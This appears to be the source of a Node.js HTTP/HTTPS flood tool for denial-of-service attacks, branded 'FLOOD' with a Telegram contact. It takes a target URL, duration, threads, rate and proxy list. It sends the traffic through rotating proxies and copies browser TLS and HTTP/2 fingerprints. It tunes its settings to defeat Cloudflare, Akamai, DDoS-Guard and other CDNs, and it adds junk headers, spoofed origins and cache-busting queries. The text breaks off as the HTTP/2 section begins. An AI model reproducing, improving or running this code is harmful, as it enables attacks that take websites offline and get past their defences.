const net = require('net');
const tls = require('tls');
const HPACK = require('hpack');
const cluster = require('cluster');
const fs = require('fs');
const https = require('https');
const http = require('http');
const os = require('os');
const crypto = require('crypto');
const { exec } = require('child_process');
const chalk = require('chalk');
const dns = require('dns');
const util = require('util');

ignoreNames = ['RequestError', 'StatusCodeError', 'CaptchaError', 'CloudflareError', 'ParseError', 'PsetTimeoutarserError', 'TimeoutError', 'JSONError', 'URLError', 'InvalidURL', 'ProxyError'];
ignoreCodes = ['SELF_SIGNED_CERT_IN_CHAIN', 'ECONNRESET', 'ERR_ASSERTION', 'ECONNREFUSED', 'EPIPE', 'EHOSTUNREACH', 'ETIMEDOUT', 'ESOCKETTIMEDOUT', 'EPROTO', 'EAI_AGAIN', 'EHOSTDOWN', 'ENETRESET', 'ENETUNREACH', 'ENONET', 'ENOTCONN', 'ENOTFOUND', 'EAI_NODATA', 'EAI_NONAME', 'EADDRNOTAVAIL', 'EAFNOSUPPORT', 'EALREADY', 'EBADF', 'ECONNABORTED', 'EDESTADDRREQ', 'EDQUOT', 'EFAULT', 'EHOSTUNREACH', 'EIDRM', 'EILSEQ', 'EINPROGRESS', 'EINTR', 'EINVAL', 'EIO', 'EISCONN', 'EMFILE', 'EMLINK', 'EMSGSIZE', 'ENAMETOOLONG', 'ENETDOWN', 'ENOBUFS', 'ENODEV', 'ENOENT', 'ENOMEM', 'ENOPROTOOPT', 'ENOSPC', 'ENOSYS', 'ENOTDIR', 'ENOTEMPTY', 'ENOTSOCK', 'EOPNOTSUPP', 'EPERM', 'EPIPE', 'EPROTONOSUPPORT', 'ERANGE', 'EROFS', 'ESHUTDOWN', 'ESPIPE', 'ESRCH', 'ETIME', 'ETXTBSY', 'EXDEV', 'UNKNOWN', 'DEPTH_ZERO_SELF_SIGNED_CERT', 'UNABLE_TO_VERIFY_LEAF_SIGNATURE', 'CERT_HAS_EXPIRED', 'CERT_NOT_YET_VALID'];

require("events").EventEmitter.defaultMaxListeners = Number.MAX_VALUE;

process
    .setMaxListeners(0)
    .on('uncaughtException', function (e) {
        if (e.code && ignoreCodes.includes(e.code) || e.name && ignoreNames.includes(e.name)) return false;
    })
    .on('unhandledRejection', function (e) {
        if (e.code && ignoreCodes.includes(e.code) || e.name && ignoreNames.includes(e.name)) return false;
    })
    .on('warning', e => {
        if (e.code && ignoreCodes.includes(e.code) || e.name && ignoreNames.includes(e.name)) return false;
    })
    .on("SIGHUP", () => {
        return 1;
    })
    .on("SIGCHILD", () => {
        return 1;
    });

const statusesQ = [];
let statuses = {};
let connOK = 0;
let connFail = 0;
let isFull = process.argv.includes('--full');
let timer = 0;
let cfray = {};
let iii = {};
let cachecontrol = {};
let STREAMID_RESET = 0;
const timestamp = Date.now();
const timestampString = timestamp.toString().substring(0, 10);
const PREFACE = "PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n";
const reqmethod = process.argv[2];
const target = process.argv[3];
const time = parseInt(process.argv[4], 10);
setTimeout(() => {
    process.exit(1);
}, time * 1000);
const threads = process.argv[5];
const ratelimit = process.argv[6];
const proxyfile = process.argv[7];
const queryIndex = process.argv.indexOf('--query');
const query = queryIndex !== -1 && queryIndex + 1 < process.argv.length ? process.argv[queryIndex + 1] : undefined;
const delayIndex = process.argv.indexOf('--delay');
const delay = delayIndex !== -1 && delayIndex + 1 < process.argv.length ? parseInt(process.argv[delayIndex + 1]) : 0;
const forceHttpIndex = process.argv.indexOf('--http');
const forceHttp = forceHttpIndex !== -1 && forceHttpIndex + 1 < process.argv.length ? process.argv[forceHttpIndex + 1] == "mix" ? undefined : parseInt(process.argv[forceHttpIndex + 1]) : "2";
const debugMode = process.argv.includes('--debug') && forceHttp != 1;
const maxFloodMode = process.argv.includes('--flood');

if (!reqmethod || !target || !time || !threads || !ratelimit || !proxyfile) {
    console.clear();
    console.log(
        chalk.white.bold('Telegram:           ') + chalk.blue.bold('    t.me/tgduc2k')
    );
    console.log(
        chalk.white.bold('Product:             ') + chalk.magenta.bold('   FLOOD')
    );
    console.log(
        chalk.white.bold('Date:                   ') + chalk.bgWhite.black.bold("concac")
    );
    console.log(
        chalk.underline.white.bold('\nUsage') + chalk.reset(':')
    );
    console.log(
        chalk.white(`     node ${process.argv[1]} <GET/POST> <target> <time> <threads> <ratelimit> <proxy>`)
    );
    console.log(
        chalk.underline.white.bold('\nExample') + chalk.reset(':')
    );
    console.log(
        chalk.italic.white(`     node ${process.argv[1]} GET "https://iristeam.sbs/" 60 8 300 proxy.txt --delay 1 --debug --query 1`)
    );
    console.log(
        chalk.underline.white.bold('\nOptions') + chalk.reset(':')
    );
    console.log(
        chalk.white('    --delay      ') + chalk.hex('#FFA500')('1-inf') + chalk.italic.white('   ~   Delay between requests.')
    );
    console.log(
        chalk.white('    --debug      ') + chalk.italic.white('        ~   Show status code.')
    );
    console.log(
        chalk.white('    --flood      ') + chalk.italic.white('        ~   Ultimate performance mode')
    );
    console.log(
        chalk.white('    --query     ') + chalk.italic.white('        ~   query string with rand ex 1 - ?robots.txt= 2 - ?randomstring 3 - ?q=fwfwwffw.')
    );
    process.exit(1);
}

if (!target.startsWith('https://')) {
    console.error('Error protocol can only https://');
    process.exit(1);
}

const url = new URL(target);
const proxy = fs.readFileSync(proxyfile, 'utf8').replace(/\r/g, '').split('\n').filter(l => l.trim().length > 0);

// ==================== ISP Detection (from concu2.js) ====================

const lookupPromise = util.promisify(dns.lookup);
let detectedISP = null;

async function detectISP() {
    try {
        const { address } = await lookupPromise(url.hostname);
        return new Promise((resolve) => {
            const req = http.get(`http://ip-api.com/json/${address}`, (res) => {
                let body = '';
                res.on('data', chunk => body += chunk);
                res.on('end', () => {
                    try {
                        const data = JSON.parse(body);
                        detectedISP = data.isp || null;
                    } catch (e) { }
                    resolve();
                });
            });
            req.on('error', () => resolve());
            req.setTimeout(5000, () => { req.destroy(); resolve(); });
        });
    } catch (e) { return; }
}

// ISP-based HTTP/2 settings (from concu2.js)
function getSettingsForISP(isp, profileSettings) {
    if (!isp) return profileSettings;

    if (isp.includes('Cloudflare')) {
        return [
            [1, 65536], [2, 0],
            [3, Math.random() < 0.5 ? 100 : 1000],
            [4, 65536], [6, 262144],
        ];
    } else if (['FDCservers', 'OVH', 'VNXCLOUD'].some(s => isp.includes(s))) {
        return [
            [1, 4096], [2, 0], [3, 128],
            [4, 65536], [5, 16777215], [6, 4294967295],
        ];
    } else if (isp.includes('Akamai')) {
        return [
            [1, 4096], [2, 0], [3, 100],
            [4, 6291456], [5, 16384], [6, 32768],
        ];
    } else if (['Fastly', 'Optitrust'].some(s => isp.includes(s))) {
        return [
            [1, 4096], [2, 0], [3, 100],
            [4, 65535], [5, 16384], [6, 4294967295],
        ];
    } else if (isp.includes('Ddos-guard')) {
        return [
            [1, 65536], [2, 0], [3, 8],
            [4, 65535], [5, 16777215], [6, 262144],
        ];
    } else if (isp.includes('Amazon')) {
        return [
            [1, 65536], [2, 0], [3, 100],
            [4, 65535], [6, 262144],
        ];
    } else if (['Microsoft', 'Vietnam Posts', 'VIETNIX'].some(s => isp.includes(s))) {
        return [
            [1, 4096], [2, 0], [3, 100],
            [4, 8388608], [5, 16384], [6, 4294967295],
        ];
    } else if (isp.includes('Google')) {
        return [
            [1, 4096], [2, 0], [3, 100],
            [4, 1048576], [5, 16384], [6, 137216],
        ];
    }

    return profileSettings;
}

// ==================== Top Domains for Spoofing (from concu2.js) ====================

const topDomains = [
    'google.com', 'youtube.com', 'facebook.com', 'baidu.com',
    'wikipedia.org', 'twitter.com', 'amazon.com', 'yahoo.com',
    'reddit.com', 'netflix.com'
];

// ==================== HTTP/2 Frame Encoding ====================

function encodeFrame(streamId, type, payload = "", flags = 0) {
    let frame = Buffer.alloc(9);
    frame.writeUInt32BE(payload.length << 8 | type, 0);
    frame.writeUInt8(flags, 4);
    frame.writeUInt32BE(streamId, 5);
    if (payload.length > 0)
        frame = Buffer.concat([frame, payload]);
    return frame;
}

function decodeFrame(data) {
    if (data.length < 9) return null;
    const lengthAndType = data.readUInt32BE(0);
    const length = lengthAndType >> 8;
    const type = lengthAndType & 0xFF;
    const flags = data.readUint8(4);
    const streamId = data.readUInt32BE(5);
    const offset = flags & 0x20 ? 5 : 0;

    let payload = Buffer.alloc(0);
    if (length > 0) {
        payload = data.subarray(9 + offset, 9 + offset + length);
        if (payload.length + offset != length) {
            return null;
        }
    }

    return {
        streamId,
        length,
        type,
        flags,
        payload
    };
}

function encodeSettings(settings) {
    const data = Buffer.alloc(6 * settings.length);
    for (let i = 0; i < settings.length; i++) {
        data.writeUInt16BE(settings[i][0], i * 6);
        data.writeUInt32BE(settings[i][1], i * 6 + 2);
    }
    return data;
}

// Fixed: was writing type=4 (SETTINGS) instead of type=3 (RST_STREAM)
function encodeRstStream(streamId, errorCode = 0) {
    const payload = Buffer.alloc(4);
    payload.writeUInt32BE(errorCode, 0);
    return encodeFrame(streamId, 3, payload, 0); // type 3 = RST_STREAM
}

// ==================== Utility Functions ====================

function randstr(length) {
    const characters = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789";
    let result = "";
    const charactersLength = characters.length;
    for (let i = 0; i < length; i++) {
        result += characters.charAt(Math.floor(Math.random() * charactersLength));
    }
    return result;
}

function randnum(minLen, maxLen) {
    const characters = '0123456789';
    const length = Math.floor(Math.random() * (maxLen - minLen + 1)) + minLen;
    let result = '';
    for (let i = 0; i < length; i++) {
        result += characters.charAt(Math.floor(Math.random() * characters.length));
    }
    return result;
}

if (url.pathname.includes("%RAND%")) {
    const endpoints = [
        'register', 'signup', 'join',
        'submit', 'contact', 'form', 'feedback',
        'create', 'add', 'new',
        'upload', 'sendfile', 'avatar',
        'comment', 'review', 'message',
        'api/register', 'api/submit', 'api/create'
    ];
    const randomValue = endpoints[Math.floor(Math.random() * endpoints.length)];
    url.pathname = url.pathname.replace("%RAND%", randomValue);
}

function generateRandomString(minLength, maxLength) {
    const characters = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789';
    const length = Math.floor(Math.random() * (maxLength - minLength + 1)) + minLength;
    let result = '';
    for (let i = 0; i < length; i++) {
        const randomIndex = Math.floor(Math.random() * characters.length);
        result += characters[randomIndex];
    }
    return result;
}

function getRandomInt(min, max) {
    return Math.floor(Math.random() * (max - min + 1)) + min;
}

// ==================== Proxy Stats ====================

const proxyStats = {};

function trackSuccess(proxyKey) {
    if (!proxyStats[proxyKey]) {
        proxyStats[proxyKey] = { successCount: 0, rateLimit: 0 };
    }
    proxyStats[proxyKey].successCount++;
}

function handle429(proxyKey) {
    if (!proxyStats[proxyKey]) return;
    if (proxyStats[proxyKey].rateLimit === 0) {
        proxyStats[proxyKey].rateLimit = proxyStats[proxyKey].successCount;
    }
    proxyStats[proxyKey].successCount = 0;
}

function getRatelimitFor(proxyKey, defaultRate) {
    if (!proxyStats[proxyKey]) return defaultRate;
    return proxyStats[proxyKey].rateLimit > 0 ? proxyStats[proxyKey].rateLimit : defaultRate;
}

// ==================== Browser Fingerprint Profiles ====================

const browserProfiles = [
    {
        name: "chrome",
        versions: () => {
            const v = getRandomInt(130, 137);
            return {
                major: v,
                ua: `Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${v}.0.0.0 Safari/537.36`,
                secChua: `"Chromium";v="${v}", "Not/A)Brand";v="8", "Google Chrome";v="${v}"`,
                platform: '"Windows"',
            };
        },
        settings: [
            [1, 65536],   // HEADER_TABLE_SIZE
            [2, 0],       // ENABLE_PUSH = off
            [3, 1000],    // MAX_CONCURRENT_STREAMS
            [4, 6291456], // INITIAL_WINDOW_SIZE (6MB - Chrome default)
            [6, 262144],  // MAX_HEADER_LIST_SIZE
        ],
        windowUpdate: 15663105, // Chrome default connection-level window
        headerOrder: "chrome",
    },
    {
        name: "chrome_mac",
        versions: () => {
            const v = getRandomInt(130, 137);
            return {
                major: v,
                ua: `Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${v}.0.0.0 Safari/537.36`,
                secChua: `"Chromium";v="${v}", "Not/A)Brand";v="8", "Google Chrome";v="${v}"`,
                platform: '"macOS"',
            };
        },
        settings: [
            [1, 65536],
            [2, 0],
            [3, 1000],
            [4, 6291456],
            [6, 262144],
        ],
        windowUpdate: 15663105,
        headerOrder: "chrome",
    },
    {
        name: "chrome_linux",
        versions: () => {
            const v = getRandomInt(130, 137);
            return {
                major: v,
                ua: `Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${v}.0.0.0 Safari/537.36`,
                secChua: `"Chromium";v="${v}", "Not/A)Brand";v="8", "Google Chrome";v="${v}"`,
                platform: '"Linux"',
            };
        },
        settings: [
            [1, 65536],
            [2, 0],
            [3, 1000],
            [4, 6291456],
            [6, 262144],
        ],
        windowUpdate: 15663105,
        headerOrder: "chrome",
    },
    {
        name: "firefox",
        versions: () => {
            const v = getRandomInt(128, 137);
            return {
                major: v,
                ua: `Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:${v}.0) Gecko/20100101 Firefox/${v}.0`,
                secChua: null,
                platform: null,
            };
        },
        settings: [
            [1, 65536],   // HEADER_TABLE_SIZE
            [2, 0],       // ENABLE_PUSH = off
            [4, 131072],  // INITIAL_WINDOW_SIZE (128KB - Firefox default)
            [6, 65536],   // MAX_HEADER_LIST_SIZE
        ],
        windowUpdate: 12517377, // Firefox default
        headerOrder: "firefox",
    },
    {
        name: "edge",
        versions: () => {
            const v = getRandomInt(130, 137);
            return {
                major: v,
                ua: `Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${v}.0.0.0 Safari/537.36 Edg/${v}.0.0.0`,
                secChua: `"Chromium";v="${v}", "Not/A)Brand";v="8", "Microsoft Edge";v="${v}"`,
                platform: '"Windows"',
            };
        },
        settings: [
            [1, 65536],
            [2, 0],
            [3, 1000],
            [4, 6291456],
            [6, 262144],
        ],
        windowUpdate: 15663105,
        headerOrder: "chrome",
    },
    {
        name: "safari",
        versions: () => {
            const v = getRandomInt(16, 18);
            const minor = getRandomInt(0, 5);
            return {
                major: v,
                ua: `Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/${v}.${minor} Safari/605.1.15`,
                secChua: null,
                platform: null,
            };
        },
        settings: [
            [1, 4096],    // HEADER_TABLE_SIZE (Safari default)
            [2, 0],       // ENABLE_PUSH = off
            [4, 2097152], // INITIAL_WINDOW_SIZE (2MB - Safari)
            [8, 1],       // ENABLE_CONNECT_PROTOCOL
        ],
        windowUpdate: 10485760, // Safari 10MB
        headerOrder: "safari",
    },
];

// ==================== TLS Fingerprint Profiles (Enhanced with GREASE from concu2.js) ====================

const defaultCiphers = crypto.constants.defaultCoreCipherList.split(":");
const greaseCiphers = "GREASE:" + [defaultCiphers[2], defaultCiphers[1], defaultCiphers[0], ...defaultCiphers.slice(3)].join(":");

const tlsProfiles = {
    chrome: {
        ciphers: [
            "TLS_AES_128_GCM_SHA256:TLS_AES_256_GCM_SHA384:TLS_CHACHA20_POLY1305_SHA256:ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-RSA-AES128-GCM-SHA256:ECDHE-ECDSA-AES256-GCM-SHA384:ECDHE-RSA-AES256-GCM-SHA384:ECDHE-ECDSA-CHACHA20-POLY1305:ECDHE-RSA-CHACHA20-POLY1305:ECDHE-RSA-AES128-SHA:ECDHE-RSA-AES256-SHA:AES128-GCM-SHA256:AES256-GCM-SHA384:AES128-SHA:AES256-SHA",
            greaseCiphers,
        ],
        sigalgs: "ecdsa_secp256r1_sha256:rsa_pss_rsae_sha256:rsa_pkcs1_sha256:ecdsa_secp384r1_sha384:rsa_pss_rsae_sha384:rsa_pkcs1_sha384:rsa_pss_rsae_sha512:rsa_pkcs1_sha512",
        ecdhCurve: "GREASE:X25519:x25519:P-256:P-384:P-521:X448",
        minVersion: "TLSv1.2",
        maxVersion: "TLSv1.3",
    },
    firefox: {
        ciphers: [
            "TLS_AES_128_GCM_SHA256:TLS_CHACHA20_POLY1305_SHA256:TLS_AES_256_GCM_SHA384:ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-RSA-AES128-GCM-SHA256:ECDHE-ECDSA-CHACHA20-POLY1305:ECDHE-RSA-CHACHA20-POLY1305:ECDHE-ECDSA-AES256-GCM-SHA384:ECDHE-RSA-AES256-GCM-SHA384:ECDHE-ECDSA-AES256-SHA:ECDHE-ECDSA-AES128-SHA:ECDHE-RSA-AES128-SHA:ECDHE-RSA-AES256-SHA:AES128-GCM-SHA256:AES256-GCM-SHA384:AES128-SHA:AES256-SHA",
            greaseCiphers,
        ],
        sigalgs: "ecdsa_secp256r1_sha256:ecdsa_secp384r1_sha384:ecdsa_secp521r1_sha512:rsa_pss_rsae_sha256:rsa_pss_rsae_sha384:rsa_pss_rsae_sha512:rsa_pkcs1_sha256:rsa_pkcs1_sha384:rsa_pkcs1_sha512",
        ecdhCurve: "GREASE:X25519:x25519:P-256:P-384:P-521:X448",
        minVersion: "TLSv1.2",
        maxVersion: "TLSv1.3",
    },
    safari: {
        ciphers: [
            "TLS_AES_128_GCM_SHA256:TLS_AES_256_GCM_SHA384:TLS_CHACHA20_POLY1305_SHA256:ECDHE-ECDSA-AES256-GCM-SHA384:ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-ECDSA-CHACHA20-POLY1305:ECDHE-RSA-AES256-GCM-SHA384:ECDHE-RSA-AES128-GCM-SHA256:ECDHE-RSA-CHACHA20-POLY1305:AES256-GCM-SHA384:AES128-GCM-SHA256",
            greaseCiphers,
        ],
        sigalgs: "ecdsa_secp256r1_sha256:rsa_pss_rsae_sha256:rsa_pkcs1_sha256:ecdsa_secp384r1_sha384:ecdsa_secp521r1_sha512:rsa_pss_rsae_sha384:rsa_pss_rsae_sha512:rsa_pkcs1_sha384:rsa_pkcs1_sha512",
        ecdhCurve: "GREASE:X25519:x25519:P-256:P-384:P-521:X448",
        minVersion: "TLSv1.2",
        maxVersion: "TLSv1.3",
    },
};

// ==================== Header Builder (Enhanced with concu2.js techniques) ====================

const acceptLanguages = [
    "en-US,en;q=0.9",
    "en-US,en;q=0.9,vi;q=0.8",
    "en-GB,en;q=0.9,en-US;q=0.8",
    "en-US,en;q=0.9,fr;q=0.8",
    "en-US,en;q=0.9,de;q=0.8",
    "en-US,en;q=0.9,ja;q=0.8",
    "en-US,en;q=0.9,ko;q=0.8",
    "en-US,en;q=0.9,zh-CN;q=0.8,zh;q=0.7",
    "de-DE,de;q=0.9,en-US;q=0.8,en;q=0.7",
    "fr-FR,fr;q=0.9,en-US;q=0.8,en;q=0.7",
    "ja-JP,ja;q=0.9,en-US;q=0.8,en;q=0.7",
    "ko-KR,ko;q=0.9,en-US;q=0.8,en;q=0.7",
    "pt-BR,pt;q=0.9,en-US;q=0.8,en;q=0.7",
    "es-ES,es;q=0.9,en-US;q=0.8,en;q=0.7",
    "ru-RU,ru;q=0.9,en-US;q=0.8,en;q=0.7",
    "zh-TW,zh;q=0.9,en-US;q=0.8,en;q=0.7",
];

function handleQuery(query) {
    if (query === '1') {
        return url.pathname + '?robots.txt=' + randstr(30) + '_' + randstr(12) + '-' + timestampString + '-0-' + 'gaNy' + randstr(8);
    } else if (query === '2') {
        return url.pathname + `?${randstr(10)}`;
    } else if (query === '3') {
        return url.pathname + '?q=' + generateRandomString(6, 7) + '&' + generateRandomString(6, 7);
    } else {
        return url.pathname;
    }
}

// Dynamic junk header generator (from concu2.js)
function generateJunkHeaders() {
    const junk = {};
    if (Math.random() < 0.5) junk['cf-sec-' + generateRandomString(1, 9)] = generateRandomString(1, 10) + '-' + generateRandomString(1, 12) + '=' + generateRandomString(1, 12);
    if (Math.random() < 0.5) junk['custom-x-with-' + generateRandomString(1, 9)] = generateRandomString(1, 10) + '-' + generateRandomString(1, 12) + '=' + generateRandomString(1, 12);
    if (Math.random() < 0.5) junk['user-x-with-' + generateRandomString(1, 9)] = generateRandomString(1, 10) + '-' + generateRandomString(1, 12) + '=' + generateRandomString(1, 12);
    junk['nodejs-c-python-' + generateRandomString(1, 9)] = generateRandomString(1, 10) + '-' + generateRandomString(1, 12) + '=' + generateRandomString(1, 12);
    return junk;
}

// Authority spoofing (from concu2.js)
function getSpoofedAuthority() {
    const base = url.hostname;
    if (Math.random() < 0.5) {
        return base + (Math.random() < 0.5 ? '.' : '');
    } else {
        return 'www.' + base + (Math.random() < 0.5 ? '.' : '');
    }
}

// Shuffle non-pseudo headers (from concu2.js)
function shuffleHeaders(headers) {
    const pseudo = headers.filter(h => h[0].startsWith(':'));
    const regular = headers.filter(h => !h[0].startsWith(':'));

    // Fisher-Yates shuffle
    for (let i = regular.length - 1; i > 0; i--) {
        const j = Math.floor(Math.random() * (i + 1));
        [regular[i], regular[j]] = [regular[j], regular[i]];
    }

    return [...pseudo, ...regular];
}

function buildHeaders(profile, versionInfo, path) {
    const lang = acceptLanguages[Math.floor(Math.random() * acceptLanguages.length)];
    const spoofedAuthority = getSpoofedAuthority();
    const randomDomain = topDomains[Math.floor(Math.random() * topDomains.length)];

    if (profile.headerOrder === "chrome") {
        // Chrome/Edge/Brave: pseudo-headers first, then specific Chrome order
        const headers = [
            [":method", reqmethod],
            [":authority", spoofedAuthority],
            [":scheme", "https"],
            [":path", path],
        ];

        // Chrome-style header ordering
        if (versionInfo.secChua) {
            headers.push(["sec-ch-ua", versionInfo.secChua]);
            headers.push(["sec-ch-ua-mobile", "?0"]);
            headers.push(["sec-ch-ua-platform", versionInfo.platform]);
        }

        // Random upgrade-insecure-requests (from concu2.js — was always "1")
        if (Math.random() < 0.5) {
            headers.push(["upgrade-insecure-requests", "1"]);
        }

        headers.push(["user-agent", versionInfo.ua]);
        headers.push(["accept", Math.random() < 0.7 ?
            "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7" :
            "application/json"]);

        // Pragma no-cache (from concu2.js)
        if (Math.random() < 0.4) {
            headers.push(["pragma", "no-cache"]);
        }

        // Random referer from top domains (from concu2.js — was only host)
        if (Math.random() < 0.75) {
            headers.push(["referer", `https://${randomDomain}/`]);
        }

        // Random origin (from concu2.js)
        if (Math.random() < 0.75) {
            if (Math.random() < 0.5) {
                headers.push(["origin", `https://${randomDomain}:${randnum(4, 4)}/`]);
            } else {
                headers.push(["origin", `https://${Math.random() < 0.5 ? 'root-admin.' : 'root-root.'}${randomDomain}`]);
            }
        }

        headers.push(["sec-fetch-site", "none"]);
        headers.push(["sec-fetch-mode", "navigate"]);
        headers.push(["sec-fetch-user", Math.random() < 0.75 ? "?1;?1" : "?1"]);
        headers.push(["sec-fetch-dest", "document"]);
        headers.push(["accept-encoding", Math.random() < 0.5 ? "gzip, deflate, br, zstd" : "gzip, deflate, br"]);
        headers.push(["accept-language", lang]);

        // Randomly add priority header (Chrome 131+)
        if (versionInfo.major >= 131 && Math.random() < 0.5) {
            headers.push(["priority", "u=0, i"]);
        }

        // Random purpose prefetch (from concu2.js)
        if (Math.random() < 0.5) {
            headers.push(["purpose", "prefetch"]);
        }

        // Random x-forwarded-for (from concu2.js)
        if (Math.random() < 0.25) {
            const rs = randstr(10);
            headers.push(["x-forwarded-for", `${rs}:${rs}`]);
        }

        // Junk headers (from concu2.js)
        const junk = generateJunkHeaders();
        for (const [k, v] of Object.entries(junk)) {
            headers.push([k, v]);
        }

        return shuffleHeaders(headers);

    } else if (profile.headerOrder === "firefox") {
        // Firefox: different pseudo-header order (:method, :path, :authority, :scheme)
        const headers = [
            [":method", reqmethod],
            [":path", path],
            [":authority", spoofedAuthority],
            [":scheme", "https"],
        ];

        headers.push(["user-agent", versionInfo.ua]);
        headers.push(["accept", Math.random() < 0.7 ?
            "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8" :
            "application/json"]);
        headers.push(["accept-language", lang]);
        headers.push(["accept-encoding", Math.random() < 0.5 ? "gzip, deflate, br, zstd" : "gzip, deflate, br"]);

        if (Math.random() < 0.75) {
            headers.push(["referer", `https://${randomDomain}/`]);
        }

        if (Math.random() < 0.4) {
            headers.push(["pragma", "no-cache"]);
        }

        if (Math.random() < 0.5) {
            headers.push(["upgrade-insecure-requests", "1"]);
        }
        headers.push(["sec-fetch-dest", "document"]);
        headers.push(["sec-fetch-mode", "navigate"]);
        headers.push(["sec-fetch-site", "none"]);
        headers.push(["sec-fetch-user", Math.random() < 0.75 ? "?1;?1" : "?1"]);

        // Firefox te: trailers
        if (Math.random() < 0.4) {
            headers.push(["te", "trailers"]);
        }

        // Firefox Priority header
        headers.push(["priority", "u=0, i"]);

        if (Math.random() < 0.5) {
            headers.push(["purpose", "prefetch"]);
        }

        if (Math.random() < 0.75) {
            if (Math.random() < 0.5) {
                headers.push(["origin", `https://${randomDomain}:${randnum(4, 4)}/`]);
            } else {
                headers.push(["origin", `https://${Math.random() < 0.5 ? 'root-admin.' : 'root-root.'}${randomDomain}`]);
            }
        }

        const junk = generateJunkHeaders();
        for (const [k, v] of Object.entries(junk)) {
            headers.push([k, v]);
        }

        return shuffleHeaders(headers);

    } else if (profile.headerOrder === "safari") {
        const headers = [
            [":method", reqmethod],
            [":scheme", "https"],
            [":authority", spoofedAuthority],
            [":path", path],
        ];

        headers.push(["accept", "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8"]);
        headers.push(["sec-fetch-site", "none"]);
        headers.push(["accept-encoding", "gzip, deflate, br"]);
        headers.push(["sec-fetch-mode", "navigate"]);
        headers.push(["user-agent", versionInfo.ua]);
        headers.push(["accept-language", lang]);
        headers.push(["sec-fetch-dest", "document"]);

        if (Math.random() < 0.75) {
            headers.push(["referer", `https://${randomDomain}/`]);
        }

        if (Math.random() < 0.4) {
            headers.push(["pragma", "no-cache"]);
        }

        const junk = generateJunkHeaders();
        for (const [k, v] of Object.entries(junk)) {
            headers.push([k, v]);
        }

        return shuffleHeaders(headers);
    }
}

// ==================== Connection Pool Manager (from lonto.js — simplified, aggressive) ====================

const TARGET_CONNECTIONS = maxFloodMode ? 1024 : 256;
let activeConnections = 0;

function spawnConnection() {
    if (activeConnections >= TARGET_CONNECTIONS) return;
    activeConnections++;
    go();
}

function connectionDied() {
    activeConnections--;
    // Stagger reconnections to avoid proxy overload thundering herd
    const jitter = maxFloodMode ? Math.floor(Math.random() * 50) : Math.floor(Math.random() * 200);
    setTimeout(() => {
        spawnConnection();
    }, jitter);
}

// ==================== Main Flood Function ====================

function go() {
    const proxyLine = proxy[~~(Math.random() * proxy.length)];
    const [proxyHost, proxyPort, proxyUser, proxyPass] = proxyLine.split(':');
    const basicAuth = proxyUser && proxyPass ? 'Proxy-Authorization: Basic ' + Buffer.from(`${proxyUser}:${proxyPass}`).toString('base64') + '\r\n' : '';

    if (!proxyPort || isNaN(proxyPort)) {
        connectionDied();
        return;
    }

    // Pick a random browser profile for this connection
    const profile = browserProfiles[Math.floor(Math.random() * browserProfiles.length)];
    const versionInfo = profile.versions();
    const tlsType = profile.headerOrder; // "chrome", "firefox", or "safari"
    const tlsProfile = tlsProfiles[tlsType];

    const netSocket = net.connect(Number(proxyPort), proxyHost, () => {
        netSocket.setNoDelay(true);
        netSocket.write(
            `CONNECT ${url.host}:443 HTTP/1.1\r\n` +
            `Host: ${url.host}:443\r\n` +
            `User-Agent: ${versionInfo.ua}\r\n` +
            `Connection: keep-alive\r\n` +
            `Proxy-Connection: keep-alive\r\n` +
            (basicAuth || '') +
            `\r\n`
        );

        netSocket.once('data', (data) => {
            if (!data.toString().includes('200')) {
                connFail++;
                netSocket.destroy();
                connectionDied();
                return;
            }
            connOK++;

            const tlsSocket = tls.connect({
                socket: netSocket,
                minVersion: tlsProfile.minVersion,
                maxVersion: tlsProfile.maxVersion,
                ciphers: tlsProfile.ciphers[Math.floor(Math.random() * tlsProfile.ciphers.length)],
                sigalgs: tlsProfile.sigalgs,
                ecdhCurve: tlsProfile.ecdhCurve,
                servername: url.hostname,
                secure: true,
                rejectUnauthorized: false,
                ALPNProtocols: ['h2'],
                sessionTimeout: 300,
                secureOptions: crypto.constants.SSL_OP_NO_RENEGOTIATION |
                    crypto.constants.SSL_OP_NO_TICKET |
                    crypto.constants.SSL_OP_NO_COMPRESSION,
            }, () => {
                tlsSocket.setNoDelay(true);
                if (!tlsSocket.alpnProtocol || tlsSocket.alpnProtocol === 'http/1.1') {
                    if (forceHttp == 2) {
                        tlsSocket.end(() => tlsSocket.destroy());
                        connectionDied();
                        return;
                    }

                    // HTTP/1.1 fallback path
                    const h1path = query ? handleQuery(query) : url.pathname;
                    const h1payl = `${reqmethod} ${h1path} HTTP/1.1\r\nHost: ${url.hostname}\r\nUser-Agent: ${versionInfo.ua}\r\nAccept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8\r\nAccept-Encoding: gzip, deflate, br\r\nAccept-Language: en-US,en;q=0.9\r\nConnection: keep-alive\r\n\r\n`;

                    function h1main() {
                        tlsSocket.write(h1payl, (err) => {
                            if (!err) {
                                setTimeout(() => {
                                    h1main();
                                }, isFull ? 1000 : 1000 / getRatelimitFor(`${proxyHost}:${proxyPort}`, parseInt(ratelimit)));
                            } else {
                                tlsSocket.end(() => tlsSocket.destroy());
                            }
                        });
                    }

                    h1main();

                    tlsSocket.on('error', () => {
                        tlsSocket.end(() => tlsSocket.destroy());
                    });
                    return;
                }

                if (forceHttp == 1) {
                    tlsSocket.end(() => tlsSocket.destroy());
                    connectionDied();
                    return;
                }

                // ==================== HTTP/2 Connection ====================

